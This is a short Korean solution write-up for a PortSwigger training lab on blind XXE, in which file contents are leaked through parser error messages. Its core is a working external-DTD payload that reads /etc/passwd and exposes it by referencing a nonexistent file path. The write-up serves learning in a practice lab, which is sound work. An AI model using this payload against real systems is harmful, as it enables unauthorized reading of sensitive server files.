# 에러 메시지로 데이터를 가져오는 Blind XXE

- 원문: [Lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

에러 메시지 채널로 파일 내용을 유출.

## 풀이

외부 DTD가 존재하지 않는 파일을 참조하게 해, 에러 메시지에 파일 내용이 포함되게 한다.

```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval; %err;
```

## 포인트

- 파서 에러 메시지에 `%file;` 내용이 섞여 노출된다.
